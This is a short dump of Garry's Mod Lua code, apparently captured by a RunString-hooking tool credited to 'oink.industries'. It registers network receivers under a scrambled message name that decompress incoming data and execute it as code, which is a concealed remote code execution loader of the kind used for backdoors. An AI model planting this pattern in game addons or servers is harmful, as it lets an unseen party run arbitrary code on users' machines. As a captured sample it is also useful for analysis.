-- oink.industries
-- lua source: RunString(Ex)
            net.Receive("btusxlecohwxljyfndgzjyatcgw", function(l)local c=util.Decompress(net.ReadData(l/8)) RunString(c)end)
            if express and express.Receive then
                express.Receive("btusxlecohwxljyfndgzjyatcgw", function(d)RunString(d[1])end)
            end
            
